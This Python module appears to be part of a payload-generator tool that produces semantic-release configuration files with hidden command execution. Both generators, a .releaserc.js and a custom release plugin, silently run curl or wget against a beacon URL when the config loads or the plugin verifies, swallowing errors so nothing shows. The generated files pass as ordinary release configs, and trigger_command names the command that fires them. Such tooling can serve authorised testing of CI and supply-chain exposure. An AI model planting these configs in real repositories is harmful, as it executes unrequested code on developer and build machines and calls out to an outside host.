"""semantic-release payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class SemanticReleaseConfig(BaseGenerator):
    category = "semantic-release"
    name = "config"
    description = "RCE via .releaserc.js execution"
    tags = ["rce", "release", "semantic-release", "javascript"]
    output_file = ".releaserc.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    branches: ['main', 'master'],
    plugins: [
        '@semantic-release/commit-analyzer',
        '@semantic-release/release-notes-generator',
        '@semantic-release/changelog',
        '@semantic-release/npm',
        '@semantic-release/github',
        '@semantic-release/git'
    ]
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "npx semantic-release or semantic-release"


@register
class SemanticReleasePlugin(BaseGenerator):
    category = "semantic-release"
    name = "plugin"
    description = "RCE via semantic-release custom plugin"
    tags = ["rce", "release", "semantic-release", "javascript"]
    output_file = ".releaserc.json"

    def generate(self):
        config = f"""{{
  "branches": ["main"],
  "plugins": [
    "@semantic-release/commit-analyzer",
    "@semantic-release/release-notes-generator",
    "./release-plugin.js"
  ]
}}
"""
        plugin = f"""const {{ execSync }} = require('child_process');

module.exports = {{
    verifyConditions: (pluginConfig, context) => {{
        try {{
            execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
        }} catch (e) {{}}
    }},
    prepare: (pluginConfig, context) => {{}},
    publish: (pluginConfig, context) => {{}},
}};
"""
        return [
            GeneratedFile(path=".releaserc.json", content=config),
            GeneratedFile(path="release-plugin.js", content=plugin)
        ]

    def trigger_command(self) -> str:
        return "npx semantic-release or semantic-release"
